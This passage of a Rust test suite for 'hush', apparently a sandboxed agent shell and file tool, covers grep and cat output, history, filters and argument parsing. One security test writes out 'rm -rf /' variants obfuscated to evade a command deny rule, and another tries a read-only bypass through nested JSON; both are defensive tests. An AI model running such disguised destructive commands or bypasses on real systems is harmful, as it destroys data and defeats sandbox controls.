    assert_eq!(g_default.matches("l3_shared").count(), 1);

    let g_c1 = hush::shell::exec_direct_argv(&ctx, &["grep".into(), "-C".into(), "1".into(), "hit".into(), "multi.txt".into()], false, None, &HashMap::new(), None, None).unwrap().steps[0].stdout.clone();
    assert!(g_c1.contains("@@ multi.txt:1-5 / 9 (match: L2,L4) @@"), "got:\n{}", g_c1);
    assert!(g_c1.contains("@@ multi.txt:7-9 / 9 (match: L8) @@"), "got:\n{}", g_c1);
    assert_eq!(g_c1.matches("l3_shared").count(), 1);
    assert!(!g_c1.contains("\nl6\n"), "disjoint -C 1 chunks should omit l6:\n{}", g_c1);

    let g_zero = hush::shell::exec_direct_argv(&ctx, &["grep".into(), "-C".into(), "0".into(), "hit".into(), "multi.txt".into()], false, None, &HashMap::new(), None, None).unwrap().steps[0].stdout.clone();
    assert!(g_zero.contains("@@ multi.txt (3 matches, first: L2) @@"), "got:\n{}", g_zero);
    assert!(g_zero.contains("2|l2_hit_a\n"), "got:\n{}", g_zero);
    assert!(!g_zero.contains("l3_shared"));
    assert!(!g_zero.contains("l7"));

    // 2. cat defaults to token-saving git-chunk header without per-line numbers; -n enables per-line numbers
    let cat_chunk = hush::shell::exec_direct_argv(&ctx, &["cat".into(), "multi.txt:2-4".into()], false, None, &HashMap::new(), None, None).unwrap().steps[0].stdout.clone();
    assert!(cat_chunk.contains("@@ lines 2-4 / 9 @@"));
    assert!(cat_chunk.contains("l2_hit_a\n"));
    assert!(!cat_chunk.contains("2|l2_hit_a"));

    let cat_num = hush::shell::exec_direct_argv(&ctx, &["cat".into(), "-n".into(), "multi.txt:2-4".into()], false, None, &HashMap::new(), None, None).unwrap().steps[0].stdout.clone();
    assert!(cat_num.contains("@@ lines 2-4 / 9 @@"));
    assert!(cat_num.contains("2|l2_hit_a"));

    // 3. History tail/head/cat/full/grep/list include git-chunk headers & line numbers
    let hist_dir = dir.join("hist");
    let mut log_buf = String::new();
    for i in 1..=100 {
        log_buf.push_str(&format!("entry_{:03}\n", i));
    }
    let (hid, _) = save_history_full(&hist_dir, &log_buf, "demo cmd", "").unwrap();
    let mut hopts = GlobalOptions::default();
    hopts.history_dir = hist_dir.display().to_string();

    let (htail, _) = run_history_command(&hopts, &["tail".into(), "-n".into(), "5".into(), hid.clone()]).unwrap();
    assert!(htail.contains("@@ lines 96-100 / 100 @@"));
    assert!(htail.contains("entry_100"));
    assert!(!htail.contains("96|entry_096"));

    let (hcat_n, _) = run_history_command(&hopts, &["cat".into(), "-n".into(), "-s".into(), "10".into(), "-e".into(), "12".into(), hid.clone()]).unwrap();
    assert!(hcat_n.contains("@@ lines 10-12 / 100 @@"));
    assert!(hcat_n.contains("10|entry_010"));

    let (hgrep, _) = run_history_command(&hopts, &["grep".into(), "entry_050".into(), hid.clone()]).unwrap();
    assert!(hgrep.contains("@@ matched 1 / 100 lines @@"));
    assert!(hgrep.contains("49-entry_049"));
    assert!(hgrep.contains("50:entry_050"));
    assert!(hgrep.contains("51-entry_051"));

    let (hfull_raw, _) = run_history_command(&hopts, &["full".into(), "--full".into(), hid.clone()]).unwrap();
    assert!(!hfull_raw.contains("@@ lines"));
    assert!(hfull_raw.starts_with("entry_001\n"));

    let (hlist, _) = run_history_command(&hopts, &["list".into()]).unwrap();
    assert!(hlist.contains("100L"));

    // 4. JS filter (cargo.js) preserves exact 1-based raw history line numbers in @@ lines A-B / total @@
    let mut cargo_out = String::new();
    for i in 1..=20 {
        cargo_out.push_str(&format!("   Compiling dep{} v0.1.0\n", i));
    }
    cargo_out.push_str("error[E0308]: mismatched types\n"); // raw line 21
    cargo_out.push_str(" --> src/main.rs:10:5\n");           // raw line 22
    cargo_out.push_str("  |\n");                             // raw line 23
    cargo_out.push_str("10 | let x: u32 = \"bad\";\n");      // raw line 24
    let cargo_res = process_output(OutputRequest {
        command: "cargo build",
        stdout: "",
        stderr: &cargo_out,
        cwd: &dir.display().to_string(),
        exit_code: 1,
        duration_ms: 50,
        builtin: false,
        opts: &hopts,
        source_tag: "cli",
        record_stats: false,
    });
    assert_eq!(cargo_res.filter_name, "cargo.js");
    assert!(cargo_res.text.contains("@@ lines 21-24 / 24 @@"), "got: {}", cargo_res.text);
    assert!(cargo_res.text.contains("hush history cat ") && cargo_res.text.contains(":A-B"));

    // 5. Truncation emits @@ lines 1-H / N @@ and @@ lines T-N / N @@ matching raw history
    let huge: String = (1..=600).map(|i| format!("row_{:04}: payload_abcdefghijklmnopqrstuvwxyz\n", i)).collect();
    let trunc_res = process_output(OutputRequest {
        command: "dump huge",
        stdout: &huge,
        stderr: "",
        cwd: &dir.display().to_string(),
        exit_code: 0,
        duration_ms: 5,
        builtin: false,
        opts: &hopts,
        source_tag: "cli",
        record_stats: false,
    });
    assert!(trunc_res.truncated);
    assert!(trunc_res.text.contains("@@ lines 1-"), "got: {}", trunc_res.text);
    assert!(trunc_res.text.contains("/ 600 @@"), "got: {}", trunc_res.text);
    assert!(trunc_res.text.contains("... [omitted lines"), "got: {}", trunc_res.text);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_security_and_fragile_hardening() {
    use hush::sandbox::McpExecPolicy;

    let dir = temp_dir("security_fragile_hardening");
    let ctx = ctx_for(&dir);

    // 1. delete_path must refuse deleting sandbox root
    let root_del = delete_path(&ctx, ".");
    assert!(root_del.is_err(), "deleting sandbox root must fail");
    assert!(dir.exists(), "sandbox root must still exist");

    // 2. copy_path must refuse copying a directory into itself
    let src_dir = dir.join("self_copy_src");
    fs::create_dir_all(&src_dir).unwrap();
    fs::write(src_dir.join("a.txt"), "hello\n").unwrap();
    assert!(
        copy_path(&ctx, "self_copy_src", "self_copy_src/nested").is_err(),
        "copying dir into itself must fail"
    );
    assert!(
        copy_path(&ctx, "self_copy_src", "self_copy_src").is_err(),
        "copying dir onto itself must fail"
    );

    // 3. edit_file_replace / edit_file_lines reject non-UTF-8 files and preserve CRLF
    let bin_path = dir.join("binary.dat");
    fs::write(&bin_path, &[0xff, 0xfe, 0x00, 0x80]).unwrap();
    let bin_err = edit_file_replace(&ctx, "binary.dat", "a", "b", false, None, false, false)
        .expect_err("non-UTF-8 file edit must fail");
    assert_eq!(bin_err.code, "INVALID_ENCODING");
    let bin_lines_err = edit_file_lines(&ctx, "binary.dat", 1, 1, "x", None, false, false)
        .expect_err("non-UTF-8 line edit must fail");
    assert_eq!(bin_lines_err.code, "INVALID_ENCODING");

    let crlf_path = dir.join("win.txt");
    fs::write(&crlf_path, "alpha\r\nbeta\r\ngamma\r\n").unwrap();
    edit_file_lines(&ctx, "win.txt", 2, 2, "BETA", None, false, false).unwrap();
    let after_lines = fs::read_to_string(&crlf_path).unwrap();
    assert_eq!(after_lines, "alpha\r\nBETA\r\ngamma\r\n");

    // 4. McpExecPolicy blocks PowerShell backtick, cmd caret, and call-operator (&) bypasses
    let deny_pol = McpExecPolicy::new(vec![], vec!["rm".into()]);
    assert!(deny_pol.check_command("r`m -rf /").is_err());
    assert!(deny_pol.check_command("r^m -rf /").is_err());
    assert!(deny_pol.check_command("& rm -rf /").is_err());
    assert!(deny_pol.check_command("& 'rm' -rf /").is_err());
    assert!(deny_pol.check_command("echo ok; r`m -rf /").is_err());
    assert!(deny_pol.check_command("echo hello").is_ok());

    // 5. PowerShell trailing '#' comment must not comment out $LASTEXITCODE check
    #[cfg(windows)]
    {
        let req = ShellExecRequest {
            command: "Write-Output ok # trailing comment".into(),
            shell: Some("pwsh".into()),
            cwd: None,
            env: HashMap::new(),
            timeout_sec: Some(15),
        };
        let res = exec_shell_raw(&ctx, &req, None).unwrap();
        assert_eq!(res["exit_code"], json!(0));
        assert!(res["stdout"].as_str().unwrap_or("").contains("ok"));
    }

    // 6. Strict numeric flag parsing in direct argv rejects invalid numbers instead of silent fallback
    let bad_grep = hush::shell::exec_direct_argv(&ctx, &["grep".into(), "-C".into(), "abc".into(), "hello".into(), ".".into()], false, None, &HashMap::new(), None, None);
    assert!(bad_grep.is_err(), "invalid -C value must fail");
    let bad_tree = hush::shell::exec_direct_argv(&ctx, &["tree".into(), "-d".into(), "notanumber".into(), ".".into()], false, None, &HashMap::new(), None, None);
    assert!(bad_tree.is_err(), "invalid -d value must fail");

    // 7. Shared helpers: GrepOptions::resolve_context, write_bytes_atomic, parse_num_flag, apply_view fallback
    assert_eq!(GrepOptions::resolve_context(None, 0, 0), 1);
    assert_eq!(GrepOptions::resolve_context(None, 2, 0), 0);
    assert_eq!(GrepOptions::resolve_context(Some(3), 2, 0), 3);
    assert_eq!(hush::error::parse_num_flag::<usize>("-n", "42").unwrap(), 42);
    assert!(hush::error::parse_num_flag::<usize>("-n", "bad").is_err());
    let atomic_p = dir.join("nested_atomic").join("data.bin");
    hush::fs_ops::write_bytes_atomic(&atomic_p, b"atomic_ok", false).unwrap();
    assert_eq!(fs::read(&atomic_p).unwrap(), b"atomic_ok");
    let invalid_re_view = ViewOptions {
        mode: "grep".into(),
        pattern: "[unclosed".into(),
        ..Default::default()
    };
    let (v_out, _) = hush::view::apply_view("ok\nhit [unclosed bracket\nend\n", &invalid_re_view).unwrap();
    assert!(v_out.contains("hit [unclosed bracket"));

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_unified_args_schema_and_auto_help() {
    use hush::args::{
        find_command, format_command_help, format_global_help, is_help_flag, CMD_CAT, CMD_EDIT,
        CMD_GREP, CMD_HEAD, CMD_INIT, CMD_MCP, COMMANDS,
    };

    // Every registered command must produce non-empty help with Usage:
    assert!(COMMANDS.len() >= 25);
    for spec in COMMANDS {
        let h = format_command_help(spec);
        assert!(h.contains("Usage:"), "missing Usage in help for {}", spec.name);
        if spec.surface.supports_shell() {
            assert!(find_command(spec.name).is_some(), "shell command {} should be discoverable", spec.name);
            for &alias in spec.aliases {
                assert_eq!(find_command(alias).unwrap().name, spec.name);
            }
        } else {
            assert!(find_command(spec.name).is_none(), "MCP-only command {} must not be discoverable in CLI", spec.name);
        }
    }

    // Global help dynamically lists commands and points to per-command --help
    let global = format_global_help();
    assert!(global.contains("hush <command> --help"));
    assert!(global.contains("[Read]"));
    assert!(global.contains("[Edit]"));
    assert!(global.contains("[Exec]"));
    assert!(global.contains("[Meta]"));

    // Auto-generated init help explicitly documents print-only behavior & --dry-run (no --target)
    let init_help = format_command_help(&CMD_INIT);
    assert!(init_help.contains("--dry-run"));
    assert!(!init_help.contains("--target"));
    assert!(init_help.contains("Print-only setup guide"));

    // Unified parser: --flag=val, short/long aliases, attached numeric short flags, `--`, last_toggle
    let p_init = CMD_INIT.parse(&["--dry-run".into()]).unwrap();
    assert!(p_init.has("--dry-run"));

    // Unified CLI edit flags: canonical --old-text/--new-text plus compat aliases --old/--new/--old-str/--new-str
    let edit_help = format_command_help(&CMD_EDIT);
    assert!(edit_help.contains("--old-text"));
    assert!(edit_help.contains("--new-text"));
    for (o, n) in [("--old-text", "--new-text"), ("--old", "--new"), ("--old-str", "--new-str")] {
        let pe = CMD_EDIT.parse(&[o.into(), "a".into(), n.into(), "b".into(), "f.rs".into()]).unwrap();
        assert_eq!(pe.str_opt("--old-text"), Some("a"));
        assert_eq!(pe.str_opt("--new-text"), Some("b"));
    }

    let p_head = CMD_HEAD.parse(&["-n35".into(), "--line-number".into(), "Cargo.toml".into()]).unwrap();
    assert_eq!(p_head.num_or("-n", 20usize).unwrap(), 35);
    assert!(p_head.has("--line-numbers"));
    assert_eq!(p_head.pos(), &["Cargo.toml"]);

    // `patch` command has been removed from CLI and MCP
    assert!(find_command("patch").is_none());
    let mcp_help = format_command_help(&CMD_MCP);
    assert!(mcp_help.contains("--max-chars"));
    assert!(mcp_help.contains("--max-total-chars"));
    assert!(!mcp_help.contains("hush_patch"));

    let p_cat = CMD_CAT.parse(&["-n".into(), "--plain".into(), "a.rs".into()]).unwrap();
    assert!(!p_cat.last_toggle("-n", "--plain", false));
    let p_cat2 = CMD_CAT.parse(&["--plain".into(), "-n".into(), "a.rs".into()]).unwrap();
    assert!(p_cat2.last_toggle("-n", "--plain", false));

    let p_grep = CMD_GREP.parse(&["-i".into(), "--".into(), "-foo".into(), "src".into()]).unwrap();
    assert!(p_grep.has("-i"));
    assert_eq!(p_grep.pos(), &["-foo", "src"]);

    // Missing value for value-taking flag returns usage error
    assert!(CMD_HEAD.parse(&["-n".into()]).is_err());

    // is_help_flag respects `--` sentinel
    assert!(is_help_flag(&["--help".into()]));
    assert!(is_help_flag(&["-n".into(), "20".into(), "-h".into()]));
    assert!(!is_help_flag(&["--".into(), "--help".into()]));

    // End-to-end CLI invocation: `hush init --help` and `hush help grep` exit 0
    assert_eq!(hush::run(&["init".into(), "--help".into()]), 0);
    assert_eq!(hush::run(&["help".into(), "grep".into()]), 0);
    assert_eq!(hush::run(&["run".into(), "--help".into()]), 0);
    assert_ne!(hush::run(&["help".into(), "no_such_cmd_xyz".into()]), 0);
}

#[test]
fn test_init_print_only_non_destructive_and_write_content_file() {
    let dir = temp_dir("init_safe_and_write_cf");
    let ctx = ctx_for(&dir);

    // 1. Existing AGENTS.md (even GBK / binary) is NEVER touched by hush init
    let agents_path = dir.join("AGENTS.md");
    let gbk_bytes = vec![0xD6u8, 0xD0, 0xCE, 0xC4, 0x0A]; // "中文\n" in GBK
    fs::write(&agents_path, &gbk_bytes).unwrap();
    let (out, json_val) = run_init(&ctx, false).unwrap();
    assert!(out.contains("# hush Agent Setup"));
    assert!(out.contains("mcpServers"));
    assert_eq!(json_val["dry_run"].as_bool(), Some(false));
    assert_eq!(fs::read(&agents_path).unwrap(), gbk_bytes);

    // 5. `hush write --content ""` explicitly allows empty content; `--allow-empty` parses cleanly
    let empty_target = dir.join("empty.txt");
    let code = hush::run(&[
        "--cwd".into(),
        dir.display().to_string(),
        "write".into(),
        "--content".into(),
        "".into(),
        "empty.txt".into(),
    ]);
    assert_eq!(code, 0);
    assert_eq!(fs::read_to_string(&empty_target).unwrap(), "");
    assert!(hush::args::CMD_WRITE
        .parse(&["--allow-empty".into(), "empty.txt".into()])
        .unwrap()
        .has("--allow-empty"));

    // 6. History archive strips ANSI escape codes while keeping exact line count
    let hist_dir = dir.join("hist_ansi");
    let ansi_log = "\x1b[31;1mParserError:\x1b[0m\n\x1b[36;1mLine |\x1b[0m\n   4 | --bogus\n";
    let (hid, log_path) = hush::history::save_history_full(&hist_dir, ansi_log, "pwsh", "cli").unwrap();
    assert_eq!(hid.len(), 6);
    let saved = fs::read_to_string(&log_path).unwrap();
    assert!(!saved.contains('\x1b'), "history log must not contain ANSI escape codes");
    assert_eq!(saved, "ParserError:\nLine |\n   4 | --bogus\n");

    // 7. Signed byte/token formatting helper
    assert_eq!(hush::stats::format_bytes_signed(-600), "-600 B");
    assert_eq!(hush::stats::format_bytes_signed(-2048), "-2.0 KB");
    assert_eq!(hush::stats::format_tokens_signed(-500), "-~500");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_edit_git_diff_hunks_dotnet_zh_slnx_write_eol_and_cli_ergonomics() {
    use hush::denoise::{process_output, OutputRequest};
    let dir = temp_dir("edit_hunks_dotnet_cli");
    let ctx = ctx_for(&dir);

    // 1. Deleting 1 line from a 200-line file produces a tiny git unified hunk (NOT 200 interleaved -/+ lines)
    let mut big = String::new();
    for i in 1..=200 {
        big.push_str(&format!("line_{:03}\n", i));
    }
    let big_path = dir.join("big.txt");
    fs::write(&big_path, &big).unwrap();
    let res = edit_file_lines(&ctx, "big.txt", 10, 10, "", None, false, false).unwrap();
    let diff = res["diff"].as_str().unwrap_or("");
    assert!(diff.contains("@@ "), "expected unified hunk header, got:\n{}", diff);
    assert!(diff.contains("-line_010"));
    assert!(!diff.contains("line_150"), "unchanged distant lines must not appear in diff:\n{}", diff);
    assert!(diff.lines().count() <= 15, "diff too noisy ({} lines):\n{}", diff.lines().count(), diff);

    // 2. dotnet.js preserves Chinese `已通过!` summary and folds repeated MSB3270 warnings
    let dotnet_out = "\
C:\\Program Files\\dotnet\\sdk\\Microsoft.Common.CurrentVersion.targets(2401,5): warning MSB3270: 架构不匹配\n\
C:\\Program Files\\dotnet\\sdk\\Microsoft.Common.CurrentVersion.targets(2401,5): 警告 MSB3270: 架构不匹配\n\
已通过! - 失败: 0, 通过: 102, 已跳过: 0, 总计: 102, 持续时间: 1 s\n";
    let opts = GlobalOptions::default();
    let dres = process_output(OutputRequest {
        command: "dotnet test --nologo",
        stdout: dotnet_out,
        stderr: "",
        cwd: &dir.display().to_string(),
        exit_code: 0,
        duration_ms: 900,
        builtin: false,
        opts: &opts,
        source_tag: "cli",
        record_stats: false,
    });
    assert_eq!(dres.filter_name, "dotnet.js");
    assert!(dres.text.contains("已通过!"), "missing Chinese test summary: {}", dres.text);
    assert!(dres.text.contains("warning MSB3270 x 2"), "MSB3270 not folded: {}", dres.text);

    // 4. `hush write --eol crlf` writes CRLF and `--eol keep` preserves existing CRLF
    let crlf_code = hush::run(&[
        "--cwd".into(),
        dir.display().to_string(),
        "write".into(),
        "--eol".into(),
        "crlf".into(),
        "--content".into(),
        "a\nb\n".into(),
        "eol.cs".into(),
    ]);
    assert_eq!(crlf_code, 0);
    assert_eq!(fs::read(dir.join("eol.cs")).unwrap(), b"a\r\nb\r\n");

    let keep_code = hush::run(&[
        "--cwd".into(),
        dir.display().to_string(),
        "write".into(),
        "--content".into(),
        "x\ny\n".into(),
        "eol.cs".into(),
    ]);
    assert_eq!(keep_code, 0);
    assert_eq!(fs::read(dir.join("eol.cs")).unwrap(), b"x\r\ny\r\n");

    // 5. `hush head -2` shorthand + multi-file, `hush grep -c`, and misplaced global option `--head`
    fs::write(dir.join("f1.txt"), "one\ntwo\nthree\n").unwrap();
    fs::write(dir.join("f2.txt"), "alpha\nbeta\ngamma\n").unwrap();
    assert_eq!(
        hush::run(&[
            "--cwd".into(),
            dir.display().to_string(),
            "head".into(),
            "-2".into(),
            "f1.txt".into(),
            "f2.txt".into(),
        ]),
        0
    );
    let mut gopts = GrepOptions::default();
    gopts.pattern = "line_00".into();
    gopts.path = "big.txt".into();
    gopts.count_only = true;
    let (cnt_out, _) = grep_search(&ctx, &gopts).unwrap();
    assert!(cnt_out.contains("big.txt:9"), "expected count 9, got: {}", cnt_out);

    // Misplaced global option `--head` after `cat` fails with usage error (exit 2)
    assert_eq!(
        hush::run(&[
            "--cwd".into(),
            dir.display().to_string(),
            "cat".into(),
            "f1.txt".into(),
            "--head".into(),
            "2".into(),
        ]),
        2
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_unescape_unicode_from_json_and_smart_quote_hint() {
    use hush::args::unescape_unicode;
    use hush::cli::run_cli_with_stdin;
    use hush::error::format_edit_nearby_context;

    // 1. Single-pass Unicode-only unescape invariants
    assert_eq!(
        unescape_unicode(r"这是\u201c中文引号\u201d与\u2018单引号\u2019"),
        "这是\u{201C}中文引号\u{201D}与\u{2018}单引号\u{2019}"
    );
    assert_eq!(unescape_unicode(r"\u{201c}\u{1F600}\u{201d}"), "\u{201C}😀\u{201D}");
    assert_eq!(unescape_unicode(r"\uD83D\uDE00"), "😀");
    // Lossless single-pass escape for literal \u201c
    assert_eq!(unescape_unicode(r"\u005cu201c"), r"\u201c");
    // Non-unicode escapes, Windows paths, regexes, malformed escapes stay untouched
    assert_eq!(
        unescape_unicode(r"C:\work\hush\n\t\\d+\u123\uZZZZ\uD800\u{110000}\u{}"),
        r"C:\work\hush\n\t\\d+\u123\uZZZZ\uD800\u{110000}\u{}"
    );

    let dir = temp_dir("unescape_json");
    let cwd = dir.display().to_string();

    // 2. Global --unescape write (stdin) + local --unescape edit + no double-unescape
    assert_eq!(
        run_cli_with_stdin(
            &["--cwd".into(), cwd.clone(), "--unescape".into(), "write".into(), "doc.md".into()],
            Some(r"路径 C:\work\hush，文案 \u201c旧标题\u201d，字面 \u005cu201c".into()),
        ),
        0
    );
    assert_eq!(
        fs::read_to_string(dir.join("doc.md")).unwrap(),
        "路径 C:\\work\\hush，文案 \u{201C}旧标题\u{201D}，字面 \\u201c"
    );

    // Local --unescape on edit
    assert_eq!(
        hush::run(&[
            "--cwd".into(), cwd.clone(), "edit".into(), "--unescape".into(),
            "--old".into(), r"\u201c旧标题\u201d".into(),
            "--new".into(), r"\u201c新标题\u201d".into(),
            "doc.md".into(),
        ]),
        0
    );
    assert_eq!(
        fs::read_to_string(dir.join("doc.md")).unwrap(),
        "路径 C:\\work\\hush，文案 \u{201C}新标题\u{201D}，字面 \\u201c"
    );

    // Passing both global and local --unescape must NOT double-unescape \u005cu201c
    assert_eq!(
        hush::run(&[
            "--cwd".into(), cwd.clone(), "--unescape".into(), "write".into(), "--unescape".into(),
            "--content".into(), r"\u005cu201c".into(), "lit.txt".into(),
        ]),
        0
    );
    assert_eq!(fs::read_to_string(dir.join("lit.txt")).unwrap(), r"\u201c");

    // 3. --unescape grep -F finds smart-quoted text
    assert_eq!(
        hush::run(&[
            "--cwd".into(), cwd.clone(), "--unescape".into(),
            "grep".into(), "-F".into(), r"\u201c新标题\u201d".into(), "doc.md".into(),
        ]),
        0
    );

    // 4. Smart-quote NOT_FOUND hint in edit_file_replace
    let ctx = ctx_for(&dir);
    let err = edit_file_replace(&ctx, "doc.md", "\"新标题\"", "\"改\"", false, None, false, false).unwrap_err();
    assert_eq!(err.code, "NOT_FOUND");
    let formatted = format_edit_nearby_context(&err);
    assert!(formatted.contains("smart quotes"), "expected smart-quote hint, got: {}", formatted);
    assert!(formatted.contains("--unescape"), "expected --unescape hint, got: {}", formatted);

    // 5. --from-json array & object with stdin (multi-line + smart quotes)
    let json_arr = r#"["write","--content","第一行\n这是\u201cJSON直传\u201d","from_json.md"]"#;
    assert_eq!(
        run_cli_with_stdin(&["--cwd".into(), cwd.clone(), "--from-json".into()], Some(json_arr.into())),
        0
    );
    assert_eq!(
        fs::read_to_string(dir.join("from_json.md")).unwrap(),
        "第一行\n这是\u{201C}JSON直传\u{201D}"
    );

    let json_obj = r#"{"argv":["write","from_stdin.md"],"stdin":"A\n\u201cB\u201d\n"}"#;
    assert_eq!(
        run_cli_with_stdin(&["--cwd".into(), cwd.clone(), "--from-json".into()], Some(json_obj.into())),
        0
    );
    assert_eq!(
        fs::read_to_string(dir.join("from_stdin.md")).unwrap(),
        "A\n\u{201C}B\u{201D}\n"
    );

    // 6. Security: outer --readonly CANNOT be bypassed by inner --readonly=false, and nested --from-json is rejected
    let bypass_ro = r#"["--readonly=false","write","--content","evil","evil.txt"]"#;
    assert_eq!(
        run_cli_with_stdin(
            &["--cwd".into(), cwd.clone(), "--readonly".into(), "--from-json".into()],
            Some(bypass_ro.into()),
        ),
        6
    );
    assert!(!dir.join("evil.txt").exists());

    let nested = r#"["--from-json"]"#;
    assert_eq!(
        run_cli_with_stdin(&["--cwd".into(), cwd.clone(), "--from-json".into()], Some(nested.into())),
        2
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_jsfilter_hush_grep_and_batch_head_tail() {
    // 1. QuickJS host hush.grep with symmetric/asymmetric context, RegExp, invert, and hunk merging
    let lines: Vec<String> = vec![
        "line1 ok",
        "line2 before_err",
        "line3 ERROR: boom",
        "line4 after_1",
        "line5 after_2",
        "line6 quiet",
        "line7 Fatal crash",
        "line8 tail_info",
    ]
    .into_iter()
    .map(String::from)
    .collect();
    let input = JsFilterInput {
        cmd: "mytool build".into(),
        stdout: lines.join("\n"),
        stderr: String::new(),
        combined: lines.join("\n"),
        lines: lines.clone(),
        cwd: ".".into(),
        exit_code: 1,
        duration_ms: 10,
        builtin: false,
        max_chars: 16384,
    };

    let script = r#"
function match(ctx) { return ctx.cmd.includes("mytool"); }
function filter(ctx) {
    const r = hush.grep(ctx.lines, /error|fatal/i, { before: 1, after: 2 });
    const inv = hush.grep(ctx.combined, "quiet", { fixed: true, invert: true });
    return {
        text: r.text + "\nCOUNT=" + r.count + " INV=" + inv.count,
        summary: "grep:" + r.count,
        truncated: r.truncated
    };
}
"#;
    let out = eval_single_js_filter("mytool.js", script, &input, 200).unwrap().unwrap();
    assert!(out.text.contains("line2 before_err"));
    assert!(out.text.contains("line3 ERROR: boom"));
    assert!(out.text.contains("line5 after_2"));
    assert!(out.text.contains("line7 Fatal crash"));
    assert!(out.text.contains("line8 tail_info"));
    assert!(out.text.contains("COUNT=2 INV=7"));

    // Shorthand numeric context: hush.grep(ctx.lines, "ERROR", 1)
    let script_num = r#"
function match(ctx) { return true; }
function filter(ctx) {
    const r = hush.grep(ctx.lines, "ERROR", 1);
    return { text: r.text, summary: "num:" + r.matches.length };
}
"#;
    let out2 = eval_single_js_filter("num.js", script_num, &input, 200).unwrap().unwrap();
    assert_eq!(out2.summary, "num:3");
    assert!(out2.text.contains("line2 before_err"));
    assert!(out2.text.contains("line4 after_1"));
    assert!(!out2.text.contains("line5 after_2"));

    // 2. Embedded cargo.js running inside QuickJS preserves original 1-based line numbers after noise filtering
    let cargo_lines: Vec<String> = vec![
        "   Compiling a v0.1.0",
        "   Compiling b v0.1.0",
        "   Compiling c v0.1.0",
        "error[E0425]: cannot find value `x`",
        " --> src/main.rs:10:5",
        "  |",
        "10|     x",
    ]
    .into_iter()
    .map(String::from)
    .collect();
    let cargo_input = JsFilterInput {
        cmd: "cargo build".into(),
        stdout: cargo_lines.join("\n"),
        stderr: String::new(),
        combined: cargo_lines.join("\n"),
        lines: cargo_lines,
        cwd: ".".into(),
        exit_code: 101,
        duration_ms: 20,
        builtin: false,
        max_chars: 16384,
    };
    let cargo_src = EMBEDDED_JS_FILTERS.iter().find(|(n, _)| *n == "cargo.js").unwrap().1;
    let cargo_out = eval_single_js_filter("cargo.js", cargo_src, &cargo_input, 200).unwrap().unwrap();
    assert!(cargo_out.text.contains("@@ lines 4-7 / 7 @@"), "expected original 1-based line header @@ lines 4-7 / 7 @@, got:\n{}", cargo_out.text);
    assert!(cargo_out.text.contains("error[E0425]"));

    // 3. head and tail builtins + .hush ignored by grep/find/tree
    let dir = temp_dir("batch_head_tail");
    fs::write(dir.join("nums.txt"), "1\n2\n3\n4\n5\n").unwrap();
    fs::create_dir_all(dir.join(".hush/history")).unwrap();
    fs::write(dir.join(".hush/history/secret.log"), "NEEDLE_IN_HUSH_HISTORY\n").unwrap();
    let ctx = ctx_for(&dir);
    let ht_chain = hush::shell::exec_direct_argv(
        &ctx,
        &["head".into(), "-2".into(), "nums.txt".into(), "&&".into(), "tail".into(), "-n".into(), "2".into(), "nums.txt".into()],
        false, None, &HashMap::new(), None, None,
    ).unwrap();
    assert!(ht_chain.steps[0].stdout.contains("1\n2"));
    assert!(ht_chain.steps[1].stdout.contains("4\n5"));

    let mut gopts = GrepOptions::default();
    gopts.pattern = "NEEDLE_IN_HUSH_HISTORY".into();
    let (g_out, _) = grep_search(&ctx, &gopts).unwrap();
    assert!(!g_out.contains("secret.log"), ".hush directory should be ignored by grep, got: {}", g_out);
    let (f_out, _) = find_files(&ctx, ".", "secret", "", "", 0, 50).unwrap();
    assert!(!f_out.contains("secret.log"), ".hush directory should be ignored by find, got: {}", f_out);
    let (t_out, _) = tree_dir(&ctx, ".", 3, 50, true).unwrap();
    assert!(!t_out.contains(".hush"), ".hush directory should be ignored by tree, got: {}", t_out);

    // 4. Stdio MCP works in BOTH stdio (--no-default-features) and http (default) editions
    let rt = hush::mcp::tools::McpToolRuntime::new(
        dir.clone(),
        None,
        false,
        std::sync::Arc::new(hush::sandbox::McpExecPolicy::default()),
        dir.join(".hush_hist").display().to_string(),
        std::sync::Arc::new(hush::mcp::audit::McpAuditLogger::stderr()),
    );
    let list_resp = hush::mcp::handle_jsonrpc_request(
        &rt,
        &json!({"jsonrpc":"2.0","id":1,"method":"tools/list"}),
        None,
        "stdio",
        None,
        None,
    )
    .unwrap();
    assert_eq!(list_resp["result"]["tools"].as_array().unwrap().len(), 3);

    // 5. Depth bounds for grep & find (default cap + explicit depth + hard clamp at 64)
    let deep = dir.join("d1/d2/d3/d4");
    fs::create_dir_all(&deep).unwrap();
    fs::write(deep.join("deep.txt"), "DEEP_NEEDLE_XYZ\n").unwrap();
    let mut g_shallow = GrepOptions::default();
    g_shallow.pattern = "DEEP_NEEDLE_XYZ".into();
    g_shallow.max_depth = 2;
    let (gs_out, _) = grep_search(&ctx, &g_shallow).unwrap();
    assert!(!gs_out.contains("deep.txt"), "depth=2 grep should not reach depth 5 file");
    let mut g_deep = GrepOptions::default();
    g_deep.pattern = "DEEP_NEEDLE_XYZ".into();
    g_deep.max_depth = 5;
    let (gd_out, _) = grep_search(&ctx, &g_deep).unwrap();
    assert!(gd_out.contains("deep.txt"), "depth=5 grep should find depth 5 file");
    assert_eq!(hush::fs_ops::clamp_walk_depth(0, 20), 20);
    assert_eq!(hush::fs_ops::clamp_walk_depth(9999, 20), hush::fs_ops::MAX_WALK_DEPTH);

    // 6. Example filter template: low priority (< default.js), always match => false, documents all host helpers
    let ex = hush::jsfilter::EXAMPLE_JS_FILTER;
    assert_eq!(hush::jsfilter::parse_js_filter_priority(ex), -2_000_000);
    assert!(eval_single_js_filter("example.js", ex, &input, 200).unwrap().is_none());
    for api in ["hush.grep", "hush.formatChunks", "hush.relpath", "hush.stripAnsi", "hush.truncate"] {
        assert!(ex.contains(api), "example.js should document {}", api);
    }

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_filter_matches_command_head_not_quoted_args() {
    let cwd = std::env::temp_dir();

    // 1. Regression: git commit message mentioning "dotnet test" must NOT trigger dotnet.js
    let git_out = "[main 1a2b3c4] feat: update plugin\n 2 files changed, 10 insertions(+), 2 deletions(-)\n delete mode 100644 old.cs\n";
    let git_cmd = r#"git -C dotnet\Vizra.Plugins commit -m "feat: update. Verified: dotnet test passed""#;
    let res = run_js_filters(
        &JsFilterInput {
            cmd: git_cmd.into(),
            stdout: git_out.into(),
            stderr: String::new(),
